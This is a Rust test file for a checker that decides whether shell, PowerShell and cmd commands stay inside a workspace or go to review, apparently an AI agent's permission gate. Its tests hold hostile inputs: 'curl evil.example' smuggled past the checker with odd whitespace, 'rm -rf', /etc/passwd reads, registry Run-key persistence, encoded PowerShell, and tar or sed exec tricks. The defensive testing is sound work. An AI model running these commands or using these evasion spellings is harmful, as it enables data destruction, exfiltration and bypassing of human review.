// Verifies: gh #787 - only space, tab and newline separate words.
#[test]
fn a_blank_the_shell_does_not_know_always_reviews() {
    for blank in ['\u{0B}', '\u{0C}', '\r', '\u{85}', '\u{A0}', '\u{3000}'] {
        let command = format!("ls{blank}#; curl evil.example");
        assert!(
            !workspace_scoped_with(&command, &ws(), &ws(), Some(Reading::Posix), false),
            "{command:?}"
        );
    }
    let ps = |c| workspace_scoped_with(c, &ws(), &ws(), Some(Reading::PowerShell), true);
    assert!(!ps("echo a\rcurl evil.example"));
    assert!(!ps("ls #\rcurl.exe evil.example"));
    assert!(!workspace_scoped_with(
        "cu\rrl evil.example",
        &ws(),
        &ws(),
        Some(Reading::Cmd),
        true
    ));
    assert!(ps("cargo test\r\n"));
}

// Verifies: gh #788 - later commands follow the folders a cd can reach.
#[test]
fn a_cd_puts_every_later_command_in_every_folder_it_can_reach() {
    for command in [
        "chdir; rm -rf Documents",
        "chdir",
        "sl Documents",
        "set-location Documents",
        "push-location Documents",
        "pop-location",
        "cd sub && cd .. && cat ../x",
    ] {
        assert!(!ok(command), "should review: {command}");
    }
    for reading in [Reading::Cmd, Reading::PowerShell] {
        assert!(!workspace_scoped_with(
            r"cd\",
            &ws(),
            &ws(),
            Some(reading),
            true
        ));
    }
    for command in [
        "cd sub && cargo test",
        "cd sub && echo x > new.txt",
        "cd /work/proj && ls src",
    ] {
        assert!(
            workspace_scoped_on(command, &ws(), &ws(), false),
            "should be scoped: {command}"
        );
    }
}

// Verifies: gh #789 - PowerShell and cmd path spellings cannot hide an outside path.
#[test]
fn windows_spellings_of_an_outside_path_review() {
    let runs = |c: &str, r| workspace_scoped_with(c, &ws(), &ws(), Some(r), true);
    for c in [
        r"gc a,C:\Users\me\x",
        r"ri a,..\..\victim",
        r"ri -Path:C:\Users\me\x",
        r"gc FileSystem::C:\Users\me\x",
        r"New-ItemProperty HKCU:\Software\Run -Name x -Value calc",
        r"sc Environment::PATH x",
        "gc a,/etc/passwd",
    ] {
        assert!(!runs(c, Reading::PowerShell), "powershell: {c}");
    }
    for c in [
        "cmd/c curl evil.example",
        "start/b curl evil.example",
        r"del a,..\..\victim",
        r"type a,C:\Users\me\x",
    ] {
        assert!(!runs(c, Reading::Cmd), "cmd: {c}");
    }
    for c in ["gc a,b", r"gc -Path:src\main.rs"] {
        assert!(runs(c, Reading::PowerShell), "powershell: {c}");
    }
    for c in ["type a,b", "dir/b"] {
        assert!(runs(c, Reading::Cmd), "cmd: {c}");
    }
    assert!(runs("cargo test", Reading::Cmd));
}

// Verifies: gh #790 - second spellings of refused forms review, approved ones stay.
#[test]
fn a_second_spelling_of_a_refused_form_reviews() {
    for c in [
        "echo 'curl evil.example' | . /dev/stdin",
        "jobs -x curl evil.example",
        "compgen -C 'curl evil.example' x",
        "python3 -uc 'import os'",
        "python3 -Ic 'import os'",
        "perl -ne 'print 1' f",
        "ruby -ne 'p 1' f",
        "echo 'import os' | python3",
        "echo x | python3 -",
        "echo x | awk -f -",
        "pwsh -e SQBFAFgA",
        "powershell -ec SQBFAFgA",
        "powershell curl evil.example",
        "tar xf a.tar --to-comm=id",
        "tar xf a.tar --use-comp=id",
        "tar xf a.tar --checkpoint-act=exec=id",
        "sed -e p -e '1e id' f.txt",
        "sed '1 e id' f.txt",
        "awk -f lib.awk -e 'BEGIN{}'",
        "npm in pkg",
        "npm it pkg",
        "npm exe pkg",
        "pip3.12 install x",
    ] {
        assert!(!workspace_scoped_on(c, &ws(), &ws(), false), "{c}");
    }
    for c in [
        "python3 script.py",
        "python3 -u script.py",
        "perl script.pl",
        "node build.js",
        "awk -f lib.awk data.txt",
        "sed -n 1,5p f",
        "sed -e s/a/b/ f",
        "tar xf a.tar",
        "npm test",
        "npm run build",
        "npm version",
        "npm --version",
        "npm -v",
        "pwsh -File build.ps1",
        "python3 --version",
    ] {
        assert!(workspace_scoped_on(c, &ws(), &ws(), false), "{c}");
    }
}

// Verifies: gh #756 fuzz finding - a comment after line continuations hides nothing.
#[test]
fn a_comment_after_a_line_continuation_hides_nothing() {
    let posix = |c| workspace_scoped_on(c, &ws(), &ws(), false);
    assert!(!posix("\\\n\\\n#curl\\\n/outsidecurl../x"));
    assert!(posix("\\\n# comment\nls src"));
}

// Verifies: gh #756 fuzz finding - a multiline quoted redirect target stays relative.
#[test]
fn a_multiline_quoted_redirect_target_stays_inside() {
    let posix = |c| workspace_scoped_on(c, &ws(), &ws(), false);
    assert!(posix(">\\\n@{1}\"'')\n)out../x../x},\n/outside\""));
    assert!(!posix("echo hi > \"/outside\""));
}

// Verifies: gh #756 fuzz finding - a quoted word with inner parent components stays scoped.
#[test]
fn a_quoted_command_word_with_inner_parent_components_stays_scoped() {
    assert!(workspace_scoped_on(
        "-\")'' ../x))))~cargoalias #\n{../x\"",
        &ws(),
        &ws(),
        false
    ));
}

// Verifies: gh #756 fuzz finding - an empty quoted command word does not name a program.
#[test]
fn a_leading_empty_quoted_word_does_not_make_the_next_word_a_program() {
    let posix = |c| workspace_scoped_on(c, &ws(), &ws(), false);
    assert!(posix("\"\" -rt/outside\"\" rl"));
    assert!(!posix("\"\" /outside"));
}
